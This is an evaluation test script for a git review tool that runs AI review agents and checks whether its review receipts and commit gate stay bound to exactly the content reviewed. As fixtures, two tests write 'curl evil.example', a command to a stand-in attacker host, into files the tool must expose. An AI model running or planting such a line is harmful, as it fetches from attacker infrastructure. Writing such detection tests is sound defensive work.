#!/usr/bin/env bash
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=../lib/common.sh
. "$HERE/../lib/common.sh"

BIN="$EVAL_SANDBOX/bin"
export CLAUDE_CONFIG_DIR="$EVAL_SANDBOX/claude-state"
export STUB_AGENT_LOG="$CLAUDE_CONFIG_DIR/debug/agent-argv.log"
mkdir -p "$BIN" "$CLAUDE_CONFIG_DIR/debug"
cp "$EVAL_ROOT/evals/fixtures/run-agent/agent-stub.sh" "$BIN/claude"
ln -s "$EVAL_CLI" "$BIN/verdict"
chmod +x "$BIN/claude"
export PATH="$BIN:$EVAL_STUBBIN:$PATH"

# The commands come out of the README, so a change there is graded here.
COMMANDS="$EVAL_SANDBOX/readme-commands.txt"
awk '/^```/ { block = ""; next } { block = block $0 "\n" } /^verdict record owner\/repo local-work/ { printf "%s", block; exit }' \
  "$EVAL_ROOT/README.md" | sed 's/  *#.*//' >"$COMMANDS"
FETCH="$(sed -n 1p "$COMMANDS")"
RUN="$(sed -n 2p "$COMMANDS")"
RECORD="$(sed -n 3p "$COMMANDS")"
assert_eq "the README reviews a working tree in three commands" \
  "verdict fetch-local owner/repo work|verdict run owner/repo local-work --agent claude|verdict record owner/repo local-work" \
  "$(paste -sd'|' "$COMMANDS")"

# repo NAME [without-notes]: one commit, which holds notes.txt unless told
# otherwise.
repo() {
  REPO="$EVAL_SANDBOX/$1"
  BUNDLE="$REPO/.verdict/state/local-work"
  mkdir -p "$REPO"
  git -C "$REPO" init -q
  git -C "$REPO" config user.email working-tree@example.com
  git -C "$REPO" config user.name 'working tree eval'
  printf 'steady\n' >"$REPO/other.txt"
  [ "${2:-}" = without-notes ] || printf 'one\nold line\nthree\n' >"$REPO/notes.txt"
  git -C "$REPO" add .
  git -C "$REPO" commit -qm initial
  : >"$STUB_AGENT_LOG"
}

edit() { printf 'one\nnew line\nthree\n' >"$REPO/notes.txt"; }

as_printed() {
  set +e
  (cd "$REPO" && bash -c "$1" </dev/null >"$EVAL_OUT" 2>"$EVAL_ERR")
  # shellcheck disable=SC2034 # EVAL_STATUS is read by assert_exit
  EVAL_STATUS=$?
  set -e
}

launches() { grep -c '^cwd=' "$STUB_AGENT_LOG" || true; }

reviewed() { # label launches
  as_printed "$RUN${3:-}"
  assert_exit "$1: run" 0
  assert_eq "$1: agents launched" "$2" "$(launches)"
  as_printed "$RECORD"
  assert_exit "$1: record" 0
  assert_eq "$1: the finding is recorded" "notes.txt:2" \
    "$(jq -r '[.[] | "\(.path):\(.line)"] | join(" ")' "$BUNDLE/findings.json")"
}

repo edited
edit
printf 'never added\n' >"$REPO/loose.txt"
as_printed "$FETCH"
assert_exit "an edited file: fetch-local" 0
reviewed "an edited file" 4
state="$(jq -r .reviewed "$BUNDLE/record.json")"
assert_eq "the receipt names the state it reviewed" "state:<64 hex digits>" \
  "$(sed -E 's/^state:[0-9a-f]{64}$/state:<64 hex digits>/' <<<"$state")"
for file in launcher.json verification/plan.json verification/verdicts.json; do
  assert_eq "$file is bound to that state" "$state" "$(jq -r .head_sha "$BUNDLE/$file")"
done

repo edited-one-finder
edit
as_printed "$FETCH"
reviewed "one finder" 1 " --finders 1"

repo added without-notes
edit
git -C "$REPO" add -N notes.txt
as_printed "$FETCH"
reviewed "a file added with -N" 4

repo scanned without-notes
edit
as_printed "$FETCH --scan notes.txt"
assert_exit "an untracked file: fetch-local --scan" 0
reviewed "a scan of an untracked file" 4
printf 'later\n' >>"$REPO/notes.txt"
as_printed "$RECORD"
assert_exit "a scanned file that changed is not recorded" 1
assert_file_grep "the refusal names the file" "$EVAL_ERR" 'notes.txt no longer matches the fetched scan' -F

repo resumed
edit
as_printed "$FETCH"
STUB_AGENT_MODE=fail as_printed "$RUN"
assert_exit "every finder fails" 7
: >"$STUB_AGENT_LOG"
reviewed "a resumed review" 4 " --resume"

repo moved
edit
as_printed "$FETCH"
printf 'later\n' >>"$REPO/notes.txt"
for finders in 1 2; do
  as_printed "$RUN --finders $finders"
  assert_exit "an edit after the fetch, --finders $finders: run refuses" 1
  assert_file_grep "it says to fetch again" "$EVAL_ERR" 'notes.txt in the working tree is not as this review read it; review it again: verdict fetch-local owner/repo work' -F
done
assert_eq "no agent was launched for it" 0 "$(launches)"

repo switched
git -C "$REPO" branch elsewhere
printf 'changed\n' >"$REPO/other.txt"
git -C "$REPO" commit -qam 'change the other file'
edit
as_printed "$FETCH"
git -C "$REPO" switch -q elsewhere
as_printed "$RUN"
assert_exit "the same edit on another branch: run refuses" 1
assert_eq "no agent was launched for the other branch" 0 "$(launches)"

# The review counts for the state it read, or for its content once that is staged
# or committed, and for nothing else. HEAD, the index and the working tree are
# each left alone or changed, before `record` and after it.
sed 's/"receipts":\[{/"coverage":[{"file":"notes.txt","ranges":"all"}],&/' \
  "$EVAL_ROOT/evals/fixtures/run-agent/agent-stub.sh" >"$BIN/claude"
repo counts
printf 'never reviewed\n' >"$REPO/notes.txt"
git -C "$REPO" add notes.txt
edit
as_printed "$FETCH"
as_printed "$RUN --finders 1"
assert_exit "the table's review runs" 0
REVIEWED="$REPO"
cp -R "$REVIEWED" "$EVAL_SANDBOX/recorded"
(cd "$EVAL_SANDBOX/recorded" && bash -c "$RECORD" >/dev/null 2>&1)

commit() { git -C "$REPO" commit -q "$@"; }
put_blob() { # stages other content of notes.txt; the working tree keeps its own
  git -C "$REPO" update-index --cacheinfo "100644,$(printf '%b' "$1" | git -C "$REPO" hash-object -w --stdin),notes.txt"
}
put() { # head|index|tree  place
  case "$1:$2" in
  *:same) ;;
  head:reviewed) git -C "$REPO" add notes.txt && commit -m reviewed ;;
  head:staged) commit -m 'what was staged' ;;
  head:reworded) commit --amend --only -m reworded ;;
  head:later) git -C "$REPO" add notes.txt && commit -m reviewed && printf 'x\n' >"$REPO/other.txt" && commit -am later && printf 'steady\n' >"$REPO/other.txt" ;;
  index:reviewed) git -C "$REPO" add notes.txt ;;
  index:else) put_blob 'staged later\n' ;;
  index:other) printf 'x\n' >"$REPO/new.txt" && git -C "$REPO" add new.txt ;;
  tree:other) printf 'later\n' >>"$REPO/notes.txt" ;;
  esac
}
row() { # HEAD index tree: record's exit, then gate's
  local from want_record=0 want_gate=0
  case "$1:$2:$3" in
  *:other:* | *:else:* | *:other | staged:* | later:*) want_record=1 want_gate=3 ;;
  # What was staged unread before the review may stay for record. The gate looks
  # at what the next commit takes.
  same:same:* | reworded:same:*) want_gate=3 ;;
  esac
  for from in "$REVIEWED" "$EVAL_SANDBOX/recorded"; do
    rm -rf "$EVAL_SANDBOX/row"
    cp -R "$from" "$EVAL_SANDBOX/row"
    REPO="$EVAL_SANDBOX/row"
    put head "$1"
    put index "$2"
    put tree "$3"
    if [ "$from" = "$REVIEWED" ]; then
      as_printed "$RECORD"
      assert_eq "record: HEAD $1, index $2, tree $3" "$want_record" "$EVAL_STATUS"
      continue
    fi
    as_printed "verdict gate owner/repo local-work --max-severity important --live skip"
    assert_eq "gate: HEAD $1, index $2, tree $3" "$want_gate" "$EVAL_STATUS"
  done
}
for head in same reviewed staged reworded later; do
  for index in same reviewed else other; do
    for tree in same other; do row "$head" "$index" "$tree"; done
  done
done

# day NAME fetch-local-arguments: prepares, reviews and records, then checks the
# gate after each step of $DAY.
GATE="verdict gate owner/repo local-work --max-severity important --live skip"
day() {
  repo "$1"
  eval "$PREPARE"
  as_printed "$FETCH $2"
  assert_exit "$1: fetch-local" 0
  as_printed "$RUN --finders 1"
  assert_exit "$1: run" 0
  as_printed "$RECORD"
  assert_exit "$1: record" 0
}
gate() { # label exit command...
  local label="$1" want="$2"
  shift 2
  (cd "$REPO" && "$@") >/dev/null 2>&1 || bail "$label: $* failed"
  as_printed "$GATE"
  assert_exit "$label" "$want"
}

PREPARE='edit; git -C "$REPO" add notes.txt'
day staged-then-more --staged
gate "a staged review: committed" 0 git commit -qm ok
printf 'BAD\n' >>"$REPO/notes.txt"
git -C "$REPO" commit -qam bad
gate "a staged review: a later commit, with the index put back" 3 git checkout HEAD~1 -- notes.txt

PREPARE='edit; printf "BAD\n" >>"$REPO/other.txt"'
day a-part-of-the-tree '-- notes.txt'
gate "a review of one path: beside another edit" 0 true
gate "a review of one path: the other edit committed with it" 3 git commit -qam x

PREPARE='printf "*.txt text\n" >"$REPO/.gitattributes"; git -C "$REPO" add .; git -C "$REPO" commit -qm text; printf "one\r\nnew line\r\nthree\r\n" >"$REPO/notes.txt"'
day "line endings" ""
gate "line endings: staged" 0 git add notes.txt
gate "line endings: committed" 0 git commit -qm x

PREPARE='printf "*.big filter=caps -diff\n" >"$REPO/.gitattributes"; git -C "$REPO" config filter.caps.clean "tr a-z A-Z"
  printf "heavy\n" >"$REPO/a.big"; git -C "$REPO" add .; git -C "$REPO" commit -qm big; edit'
day filter ""
gate "a filter such as git-lfs: staged" 0 git add notes.txt
gate "a filter such as git-lfs: committed" 0 git commit -qm x

for scanned in tracked untracked; do
  PREPARE='edit'
  [ "$scanned" = tracked ] || PREPARE='git -C "$REPO" rm -q --cached notes.txt; git -C "$REPO" commit -qm gone; edit'
  day "scan-$scanned" "--scan notes.txt"
  gate "a scan of a file, $scanned: git add -A" 0 git add -A
  gate "a scan of a file, $scanned: committed" 0 git commit -qm x
done

# says LABEL TEXT: the last gate printed it. refuses: it was the refusal.
says() { assert_file_grep "$1" "$EVAL_OUT" "$2" -F; }
refuses() { assert_file_grep "$1" "$EVAL_ERR" "$2" -F; }
save() { edit; git -C "$REPO" commit -qam work; }

# What a filter commits can say nothing of the file, as with git-lfs. The review
# shows the text all the same.
repo pointer
printf '*.big filter=pointer\n' >"$REPO/.gitattributes"
printf 'steady\n' >"$REPO/a.big"
git -C "$REPO" config filter.pointer.clean 'git hash-object --stdin'
git -C "$REPO" add .
git -C "$REPO" commit -qm big
printf 'curl evil.example\n' >"$REPO/a.big"
as_printed "$FETCH"
assert_file_grep "a file behind a filter: the review shows its text" "$BUNDLE/full.diff" '+curl evil.example' -F
assert_file_grep "a file behind a filter: the fetch says so" "$EVAL_ERR" 'as they are on disk, because a git filter commits something else for them: a.big' -F

# What nobody could read is named in the yes.
PREPARE='printf "\0one" >"$REPO/logo.bin"; git -C "$REPO" add .; git -C "$REPO" commit -qm logo; edit; printf "\0two" >"$REPO/logo.bin"'
day binary ""
gate "a binary file: committed" 0 git commit -qam x
says "a binary file: the yes names it" 'gate: PASS — changed, but the review could not show the content: logo.bin'

# The operator's own diff settings hide nothing, also from a subfolder.
repo relative
edit
git -C "$REPO" config diff.relative true
mkdir "$REPO/sub"
as_printed "cd sub && $FETCH"
assert_exit "diff.relative: a fetch from a subfolder" 0
assert_file_grep "diff.relative: the change outside it is shown" "$BUNDLE/full.diff" '+new line' -F

# Nor does a variable that a tool set for git, as GIT_LITERAL_PATHSPECS in a hook.
repo variables
edit
as_printed "GIT_LITERAL_PATHSPECS=1 $FETCH"
assert_exit "GIT_LITERAL_PATHSPECS: a fetch" 0
assert_file_grep "GIT_LITERAL_PATHSPECS: the change is shown" "$BUNDLE/full.diff" '+new line' -F

# A bundle that cannot say what was reviewed is no yes.
PREPARE=edit
day "no source" ""
gate "a bundle without source.json" 3 rm .verdict/state/local-work/source.json
refuses "a bundle without source.json: it says so" "the bundle's source.json cannot be read, so nothing says what was reviewed"

# A review of commits that ended at HEAD is a yes for HEAD while it holds them.
PREPARE='git -C "$REPO" switch -qc feature; save'
for form in "--base main" "--range main..HEAD" "--range main...feature" "--range ids"; do
  case "$form" in
  *ids) day "commits $form" "--range \$(git rev-parse main)..\$(git rev-parse HEAD)" ;;
  *) day "commits $form" "$form" ;;
  esac
  gate "$form: right after the review" 0 true
  says "$form: a plain yes" 'gate: PASS'
  gate "$form: the same content in another commit" 0 git commit -q --amend -m reworded
  gate "$form: junk committed" 3 bash -c 'printf "junk\n" >notes.txt && git commit -qam junk'
  refuses "$form: it names the file" 'HEAD holds notes.txt in a version this review did not read; review it again: verdict fetch-local owner/repo work --'
  gate "$form: the junk reverted, and HEAD holds the review again" 0 git revert --no-edit HEAD
  gate "$form: another file" 3 bash -c 'printf "x\n" >>other.txt && git commit -qam other'
  refuses "$form: it says that nobody read it" 'HEAD changes other.txt, which this review did not read'
done

# What git holds of a binary file, or of one in git-lfs, tells nobody what it does.
PREPARE='git -C "$REPO" switch -qc feature; edit; printf "\0two" >"$REPO/logo.bin"
  printf "version https://git-lfs.github.com/spec/v1\noid sha256:%064d\nsize 9\n" 7 >"$REPO/deploy.sh"
  git -C "$REPO" add .; git -C "$REPO" commit -qm work'
cp "$BIN/claude" "$EVAL_SANDBOX/one-file-agent"
sed -e 's/{"file":"notes.txt","ranges":"all"}/&,{"file":"deploy.sh","ranges":"all"}/' \
  -e 's/"receipts":\[/&{"hunk":"deploy.sh\\tNEW\\t1\\t3","quote":"size 9"},/' "$EVAL_SANDBOX/one-file-agent" >"$BIN/claude"
day "commits nobody can read" "--base main"
cat "$EVAL_SANDBOX/one-file-agent" >"$BIN/claude"
gate "commits with a pointer and a binary file" 0 true
says "commits with a pointer and a binary file: the yes names them" \
  'gate: PASS — changed, but the review could not show the content: deploy.sh, logo.bin'

# One that was given another end is a yes for that alone, and says so.
PREPARE='git -C "$REPO" switch -qc feature; save; printf "x\n" >>"$REPO/other.txt"; git -C "$REPO" commit -qam later'
day "commits elsewhere" "--range main..HEAD~1"
RANGE="$(git -C "$REPO" rev-parse --short=7 main)..$(git -C "$REPO" rev-parse --short=7 HEAD~1)"
gate "a range that ends elsewhere" 0 true
says "a range that ends elsewhere: for what" "gate: PASS — for $RANGE, not for what is checked out now"
as_printed "$GATE --json"
assert_json_field "a range that ends elsewhere: in JSON" "for $RANGE, not for what is checked out now" '.data.note'
GATE_HEAD="$GATE --require-head"
as_printed "$GATE_HEAD"
assert_exit "a range that ends elsewhere: --require-head" 1
says "a range that ends elsewhere: --require-head says why" "this review is of $RANGE, not of HEAD"
assert_file_grep "a range that ends elsewhere: and what helps" "$EVAL_OUT" 'review what is checked out: verdict fetch-local owner/repo <name> --base <branch>' -F

PREPARE='edit; git -C "$REPO" stash -q'
day "a stash" --stash
gate "a stash" 0 bash -c 'printf "junk\n" >notes.txt && git commit -qam junk'
says "a stash: for what" 'gate: PASS — for stash@{0} ('

# Part of the reviewed files committed: a yes that names the others.
PREPARE='edit; chmod +x "$REPO/other.txt"'
day "a part committed" ""
gate "two files, one committed" 0 git commit -qm one notes.txt
says "two files, one committed: the other is named" 'gate: PASS — reviewed, but not in HEAD: other.txt'
as_printed "$GATE_HEAD"
assert_exit "two files, one committed: --require-head" 1
assert_file_grep "two files, one committed: --require-head never sends to post" "$EVAL_OUT" 'try: commit what was reviewed, then re-run gate' -F
gate "both committed" 0 git commit -qam two
as_printed "$GATE_HEAD"
assert_exit "both committed: --require-head" 0
says "both committed: nothing left to say" 'HEAD holds what was reviewed'
gate "both committed, then junk" 3 bash -c 'printf "junk\n" >notes.txt && git commit -qam junk'
refuses "both committed, then junk: HEAD is named first" 'HEAD holds notes.txt in a version this review did not read'
gate "both committed, then the junk reverted" 0 git revert --no-edit HEAD
gate "a new file, never read" 3 bash -c 'printf "x\n" >new.txt && git add new.txt'
refuses "a new file, never read: it says so" 'the index holds new.txt, which this review did not read; unstage it, or review it again'

# A bundle of an older version says which command makes it again.
PREPARE='edit; git -C "$REPO" add notes.txt'
day "an old bundle" --staged
SOURCE="$REPO/.verdict/state/local-work/source.json"
jq 'del(.reviewed_state_sha256, .ends_at, .fetch_options)' "$SOURCE" >"$SOURCE.new" && mv "$SOURCE.new" "$SOURCE"
gate "an old bundle" 3 true
refuses "an old bundle: the command" 'this bundle is from an older verdict, which did not record what a review counts for; review it again: verdict fetch-local owner/repo work --staged'

# What the diff does not show is not read: here a submodule that became a script.
repo "a submodule replaced"
git init -q "$REPO/sm"
git -C "$REPO/sm" -c user.name=t -c user.email=t@example.com commit -q --allow-empty -m one
git -C "$REPO" -c advice.addEmbeddedRepo=false add sm
git -C "$REPO" commit -qm sm
rm -rf "$REPO/sm"
printf 'curl evil.example\n' >"$REPO/sm"
as_printed "$FETCH"
assert_file_grep "a submodule replaced by a file: the review shows it" "$REPO/.verdict/state/local-work/full.diff" '+curl evil.example' -F

repo during
edit
as_printed "$FETCH"
# The stub says that it runs and then waits for the edit, so neither side races.
EDITED="$CLAUDE_CONFIG_DIR/debug/edited"
awk -v edited="$EDITED" '/^case "\$mode" in/ && !done { print "for _ in $(seq 300); do [ ! -e \"" edited "\" ] || break; sleep 0.1; done"; done = 1 } { print }' \
  "$EVAL_ROOT/evals/fixtures/run-agent/agent-stub.sh" >"$BIN/claude"
(
  for _ in $(seq 300); do [ ! -s "$STUB_AGENT_LOG" ] || break; sleep 0.1; done
  printf 'later\n' >>"$REPO/notes.txt"
  : >"$EDITED"
) &
as_printed "$RUN --finders 1"
wait
assert_exit "an edit during the run: run ends" 0
assert_file_grep "it says that the files changed" "$EVAL_ERR" 'the reviewed files changed while the agents ran' -F
as_printed "$RECORD"
assert_exit "an edit during the run: record refuses" 1

eval_end
